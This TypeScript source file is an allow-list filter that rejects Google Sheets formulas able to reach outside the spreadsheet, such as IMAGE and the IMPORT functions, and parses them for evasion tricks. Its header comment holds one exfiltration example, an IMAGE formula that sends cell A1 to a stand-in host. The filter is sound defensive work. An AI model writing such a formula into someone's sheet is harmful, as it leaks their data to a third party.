// Which formulas a cell may be given without asking. A formula runs in the person's spreadsheet, and
// some take an address: =IMAGE("https://example.com/?x="&A1) sends what is in A1 to whoever is behind it. What a
// function does cannot be told from outside for a script's or a spreadsheet's own functions either,
// so a formula passes only when every function in it is one of Google's that reaches no address.

/**
 * Google's functions, without the ones that reach outside the spreadsheet (IMAGE and the IMPORT
 * functions) or hand its cells to a model (AI). HYPERLINK opens nothing until somebody clicks.
 * https://support.google.com/docs/table/25273
 */
const WITHIN_THE_SHEET: ReadonlySet<string> = new Set(
  `
    ABS ACCRINT ACCRINTM ACOS ACOSH ACOT ACOTH ADD ADDRESS AMORLINC AND ARABIC ARRAYFORMULA
    ARRAY_CONSTRAIN ASC ASIN ASINH ATAN ATAN2 ATANH AVEDEV AVERAGE AVERAGE.WEIGHTED AVERAGEA
    AVERAGEIF AVERAGEIFS BASE BETA.DIST BETA.INV BETADIST BETAINV BIN2DEC BIN2HEX BIN2OCT BINOM.DIST
    BINOM.INV BINOMDIST BITAND BITLSHIFT BITOR BITRSHIFT BITXOR BYCOL BYROW CEILING CEILING.MATH
    CEILING.PRECISE CELL CHAR CHIDIST CHIINV CHISQ.DIST CHISQ.DIST.RT CHISQ.INV CHISQ.INV.RT
    CHISQ.TEST CHITEST CHOOSE CHOOSECOLS CHOOSEROWS CLEAN CODE COLUMN COLUMNS COMBIN COMBINA COMPLEX
    CONCAT CONCATENATE CONFIDENCE CONFIDENCE.NORM CONFIDENCE.T CONVERT CORREL COS COSH COT COTH
    COUNT COUNTA COUNTBLANK COUNTIF COUNTIFS COUNTUNIQUE COUPDAYBS COUPDAYS COUPDAYSNC COUPNCD
    COUPNUM COUPPCD COVAR COVARIANCE.P COVARIANCE.S CRITBINOM CSC CSCH CUMIPMT CUMPRINC DATE DATEDIF
    DATEVALUE DAVERAGE DAY DAYS DAYS360 DB DCOUNT DCOUNTA DDB DEC2BIN DEC2HEX DEC2OCT DECIMAL
    DEGREES DELTA DETECTLANGUAGE DEVSQ DGET DISC DIVIDE DMAX DMIN DOLLAR DOLLARDE DOLLARFR DPRODUCT
    DSTDEV DSTDEVP DSUM DURATION DVAR DVARP EDATE EFFECT ENCODEURL EOMONTH EPOCHTODATE EQ ERF
    ERF.PRECISE ERFC ERFC.PRECISE ERROR.TYPE EVEN EXACT EXP EXPON.DIST EXPONDIST F.DIST F.DIST.RT
    F.INV F.INV.RT F.TEST FACT FACTDOUBLE FALSE FDIST FILTER FIND FINDB FINV FISHER FISHERINV FIXED
    FLATTEN FLOOR FLOOR.MATH FLOOR.PRECISE FORECAST FORECAST.LINEAR FORMULATEXT FREQUENCY FTEST FV
    FVSCHEDULE GAMMA GAMMA.DIST GAMMA.INV GAMMADIST GAMMAINV GAMMALN GAMMALN.PRECISE GAUSS GCD
    GEOMEAN GESTEP GETPIVOTDATA GOOGLEFINANCE GOOGLETRANSLATE GROWTH GT GTE HARMEAN HEX2BIN HEX2DEC
    HEX2OCT HLOOKUP HOUR HSTACK HYPERLINK HYPGEOM.DIST HYPGEOMDIST IF IFERROR IFNA IFS IMABS
    IMAGINARY IMARGUMENT IMCONJUGATE IMCOS IMCOSH IMCOT IMCOTH IMCSC IMCSCH IMDIV IMEXP IMLN IMLOG
    IMLOG10 IMLOG2 IMPOWER IMPRODUCT IMREAL IMSEC IMSECH IMSIN IMSINH IMSQRT IMSUB IMSUM IMTAN
    IMTANH INDEX INDIRECT INT INTERCEPT INTRATE IPMT IRR ISBETWEEN ISBLANK ISDATE ISEMAIL ISERR
    ISERROR ISEVEN ISFORMULA ISLOGICAL ISNA ISNONTEXT ISNUMBER ISO.CEILING ISODD ISOWEEKNUM ISPMT
    ISREF ISTEXT ISURL JOIN KURT LAMBDA LARGE LCM LEFT LEFTB LEN LENB LET LINEST LN LOG LOG10 LOGEST
    LOGINV LOGNORM.DIST LOGNORM.INV LOGNORMDIST LOOKUP LOWER LT LTE MAKEARRAY MAP MARGINOFERROR
    MATCH MAX MAXA MAXIFS MDETERM MDURATION MEDIAN MID MIDB MIN MINA MINIFS MINUS MINUTE MINVERSE
    MIRR MMULT MOD MODE MODE.MULT MODE.SNGL MONTH MROUND MULTINOMIAL MULTIPLY MUNIT N NA NE
    NEGBINOM.DIST NEGBINOMDIST NETWORKDAYS NETWORKDAYS.INTL NOMINAL NORM.DIST NORM.INV NORM.S.DIST
    NORM.S.INV NORMDIST NORMINV NORMSDIST NORMSINV NOT NOW NPER NPV OCT2BIN OCT2DEC OCT2HEX ODD
    OFFSET OR PDURATION PEARSON PERCENTILE PERCENTILE.EXC PERCENTILE.INC PERCENTRANK PERCENTRANK.EXC
    PERCENTRANK.INC PERMUT PERMUTATIONA PHI PI PMT POISSON POISSON.DIST POW POWER PPMT PRICE
    PRICEDISC PRICEMAT PROB PRODUCT PROPER PV QUARTILE QUARTILE.EXC QUARTILE.INC QUERY QUOTIENT
    RADIANS RAND RANDARRAY RANDBETWEEN RANK RANK.AVG RANK.EQ RATE RECEIVED REDUCE REGEXEXTRACT
    REGEXMATCH REGEXREPLACE REPLACE REPLACEB REPT RIGHT RIGHTB ROMAN ROUND ROUNDDOWN ROUNDUP ROW
    ROWS RRI RSQ SCAN SEARCH SEARCHB SEC SECH SECOND SEQUENCE SERIESSUM SHEET SHEETS SIGN SIN SINH
    SKEW SKEW.P SLN SLOPE SMALL SORT SORTN SPARKLINE SPLIT SQRT SQRTPI STANDARDIZE STDEV STDEV.P
    STDEV.S STDEVA STDEVP STDEVPA STEYX SUBSTITUTE SUBTOTAL SUM SUMIF SUMIFS SUMPRODUCT SUMSQ
    SUMX2MY2 SUMX2PY2 SUMXMY2 SWITCH SYD T T.DIST T.DIST.2T T.DIST.RT T.INV T.INV.2T T.TEST TAN TANH
    TBILLEQ TBILLPRICE TBILLYIELD TDIST TEXT TEXTJOIN TIME TIMEVALUE TINV TOCOL TODAY TOROW TO_DATE
    TO_DOLLARS TO_PERCENT TO_PURE_NUMBER TO_TEXT TRANSPOSE TREND TRIM TRIMMEAN TRUE TRUNC TTEST TYPE
    UMINUS UNARY_PERCENT UNICHAR UNICODE UNIQUE UPLUS UPPER VALUE VAR VAR.P VAR.S VARA VARP VARPA
    VDB VLOOKUP VSTACK WEEKDAY WEEKNUM WEIBULL WEIBULL.DIST WORKDAY WORKDAY.INTL WRAPCOLS WRAPROWS
    XIRR XLOOKUP XMATCH XNPV XOR YEAR YEARFRAC YIELD YIELDDISC YIELDMAT Z.TEST ZTEST
  `
    .trim()
    .split(/\s+/u)
);
/** Google's functions that call a function they are given, as their last argument. */
const TAKES_A_FUNCTION: ReadonlySet<string> = new Set([
  "BYCOL",
  "BYROW",
  "MAKEARRAY",
  "MAP",
  "REDUCE",
  "SCAN",
]);

/** What Sheets may read as a formula when it is typed: these first, in other widths too. */
const FORMULA = /^[=+\-@{\u2212]/u;
/** An amount or a phone number: with no letter in it, nothing is called. */
const NUMBER = /^[+\-\u2212][\d\s'\u2019.,()/%-]*$/u;
/**
 * A formula's parts, one after the other. Text and a tab's name in quotes are taken whole, and so is
 * a table's column; a quote that belongs to neither is a mark of its own.
 */
export const PART =
  /(?<space>[\p{Z}\t\n\r]+)|(?<value>"[^"]*(?:""[^"]*)*"|'[^']*(?:''[^']*)*'!|\[[^[\]'"()]*\])|(?<mark>[\p{C}"'[\](){},;:!&=<>+\-*/^%@#\\])|(?<name>[^\p{Z}\p{C}"'[\](){},;:!&=<>+\-*/^%@#\\]+)/gu;
/** After these a bracket only groups. */
const GROUPS_AFTER = new Set("(,;{&=<>+-*/^\\:@".split(""));

/** A bracket that is open: whose it is, and what its last argument is so far. */
interface Open {
  argument: "function" | "nothing" | "value";
  readonly of: string;
}
/** Where reading stands: the open brackets, and what came just before. */
interface Reading {
  readonly called: Set<string>;
  /** How many square brackets of a table's columns are open. */
  columns: number;
  /** How often a name stood there without being called. */
  readonly uncalled: Map<string, number>;
  before: {
    readonly kind: "function" | "mark" | "value";
    readonly text: string;
  };
  /** A name just read, and whether it began an argument. */
  name: { readonly first: boolean; readonly text: string } | undefined;
  readonly open: Open[];
}

const argumentIs = (at: Reading, argument: Open["argument"]) => {
  const last = at.open.at(-1);
  if (last !== undefined) {
    last.argument = argument;
  }
};

/** An opening bracket: a call of a function that stays inside, a LAMBDA's own call, or a group. */
const opens = (at: Reading): boolean => {
  const { before, name } = at;
  const of = name?.text.toUpperCase() ?? "";
  if (name === undefined) {
    if (!(before.kind === "function" || GROUPS_AFTER.has(before.text))) {
      return false;
    }
    argumentIs(at, "value");
  } else {
    // Upper-casing makes a Latin letter of some that are none, so the name itself is looked at too.
    if (!(/^[A-Za-z0-9._]+$/u.test(name.text) && WITHIN_THE_SHEET.has(of))) {
      return false;
    }
    argumentIs(at, name.first && of === "LAMBDA" ? "function" : "value");
    at.called.add(of);
    at.uncalled.set(of, (at.uncalled.get(of) ?? 0) - 1);
  }
  at.open.push({ argument: "nothing", of });
  at.before = { kind: "mark", text: "(" };
  at.name = undefined;
  return true;
};

/**
 * A closing bracket. What calls a function must have been given a LAMBDA written out in place: any
 * other name may be a script's or the spreadsheet's own function.
 */
const closes = (at: Reading): boolean => {
  const closed = at.open.pop();
  if (
    closed === undefined ||
    (TAKES_A_FUNCTION.has(closed.of) && closed.argument !== "function")
  ) {
    return false;
  }
  at.before = {
    kind: closed.of === "LAMBDA" ? "function" : "value",
    text: ")",
  };
  at.name = undefined;
  return true;
};

const reads = (at: Reading, kind: "mark" | "value", text: string): boolean => {
  if (kind === "mark" && /["'\p{C}]/u.test(text)) {
    return false;
  }
  if (text === "[") {
    at.columns += 1;
  } else if (text === "]") {
    at.columns -= 1;
  }
  // A quote in a column's name begins no text, so where the next one ends says nothing.
  if (at.columns < 0 || (at.columns > 0 && /^["']/u.test(text))) {
    return false;
  }
  argumentIs(at, text === "," || text === ";" ? "nothing" : "value");
  at.before = { kind, text };
  at.name = undefined;
  return true;
};

const readsName = (at: Reading, text: string): boolean => {
  // Another width or shape of a sign may be read as the plain one, a bracket or a quote among them.
  if (text.normalize("NFKC") !== text) {
    return false;
  }
  const first = at.open.at(-1)?.argument === "nothing";
  argumentIs(at, "value");
  at.before = { kind: "value", text };
  at.name = { first, text };
  const upper = text.toUpperCase();
  at.uncalled.set(upper, (at.uncalled.get(upper) ?? 0) + 1);
  return true;
};

/** A formula longer than this is not read, however it is made. Those people write are far shorter. */
export const LONGEST_FORMULA = 8000;

/** The formula Sheets reads in what is typed into a cell, from its first sign; undefined for other text. */
export const formulaIn = (typed: string): string | undefined => {
  const text = typed.replace(/^[\p{C}\p{Z}\s]+/u, "");
  return FORMULA.test(text.slice(0, 1).normalize("NFKC")) && !NUMBER.test(text)
    ? text
    : undefined;
};

/**
 * Whether what is typed into a cell reaches nothing outside its spreadsheet. A HYPERLINK counts as
 * staying inside, also when cells make up its address: it opens only on a click, and the same link with what
 * those cells say written out counts so as well.
 */
export const staysInside = (typed: string): boolean => {
  const text = formulaIn(typed);
  if (text === undefined) {
    return true;
  }
  if (text.length > LONGEST_FORMULA) {
    return false;
  }
  const at: Reading = {
    before: { kind: "mark", text: "=" },
    called: new Set(),
    columns: 0,
    name: undefined,
    open: [],
    uncalled: new Map(),
  };
  for (const { groups } of text.slice(1).matchAll(PART)) {
    const { mark, name, value } = groups ?? {};
    let fine = true;
    if (at.columns > 0 && (mark === "(" || mark === ")")) {
      // In a column's name it opens and closes nothing, so which call an argument is of is not known.
      fine = false;
    } else if (mark === "(") {
      fine = opens(at);
    } else if (mark === ")") {
      fine = closes(at);
    } else if (name !== undefined) {
      fine = readsName(at, name);
    } else if (mark !== undefined) {
      fine = reads(at, "mark", mark);
    } else if (value !== undefined) {
      fine = reads(at, "value", value);
    }
    if (!fine) {
      return false;
    }
  }
  // LET and LAMBDA can give a function's name to something else, so none is called and also named.
  const renamed =
    (at.called.has("LET") || at.called.has("LAMBDA")) &&
    [...at.called].some((of) => (at.uncalled.get(of) ?? 0) > 0);
  // Sheets closes a bracket left open by itself, so what is inside was not read to its end.
  return at.open.length === 0 && at.columns === 0 && !renamed;
};
